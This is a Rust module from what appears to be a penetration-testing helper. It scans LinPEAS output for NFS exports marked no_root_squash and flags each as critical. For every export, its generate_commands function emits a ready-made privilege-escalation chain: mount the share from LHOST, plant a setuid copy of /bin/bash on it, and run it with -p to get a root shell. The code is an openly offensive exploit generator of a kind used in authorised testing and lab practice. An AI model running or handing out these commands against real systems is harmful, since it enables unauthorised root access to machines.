//! Detect NFS no_root_squash privilege escalation from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn prefix_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^[^\s:]+:\s+").unwrap())
}

fn export_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // Anchored at line start (Python re.match).
    RE.get_or_init(|| Regex::new(r"(?i)^(/\S+)\s+[\*\w].*no_root_squash").unwrap())
}

pub fn parse_nfs_section(section_text: &str) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();

    for raw_line in section_text.lines() {
        let line = raw_line.trim();
        if line.is_empty() {
            continue;
        }
        let line = prefix_re().replace(line, "").into_owned();
        let Some(m) = export_re().captures(&line) else {
            continue;
        };
        let path = m[1].to_string();
        if !paths.contains(&path) {
            paths.push(path);
        }
    }
    paths
}

pub fn generate_commands(export_path: &str) -> Vec<String> {
    vec![
        format!("mkdir /tmp/nfs_mount && mount -t nfs LHOST:{export_path} /tmp/nfs_mount"),
        "cp /bin/bash /tmp/nfs_mount/rootbash && chmod +s /tmp/nfs_mount/rootbash".to_string(),
        format!("{export_path}/rootbash -p"),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_nfs_section(section_text)
        .into_iter()
        .map(|export_path| Finding {
            export_path: Some(export_path.clone()),
            severity: "CRITICAL".to_string(),
            ftype: "nfs".to_string(),
            commands: generate_commands(&export_path),
            ..Default::default()
        })
        .collect()
}
